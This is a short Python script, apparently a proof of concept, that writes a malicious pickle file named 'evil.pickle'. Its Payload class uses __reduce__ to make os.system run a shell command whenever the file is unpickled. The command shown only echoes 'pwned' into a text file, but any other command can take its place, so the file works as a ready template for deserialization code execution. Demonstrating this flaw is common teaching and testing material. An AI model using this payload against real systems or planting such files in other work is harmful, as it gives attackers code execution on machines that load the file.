import os
import pickle

class Payload:
    def __reduce__(self):
        return (os.system, ("echo pwned by a pickle > pwned.txt",))

with open("evil.pickle", "wb") as f:
    pickle.dump(Payload(), f)
print("wrote evil.pickle")
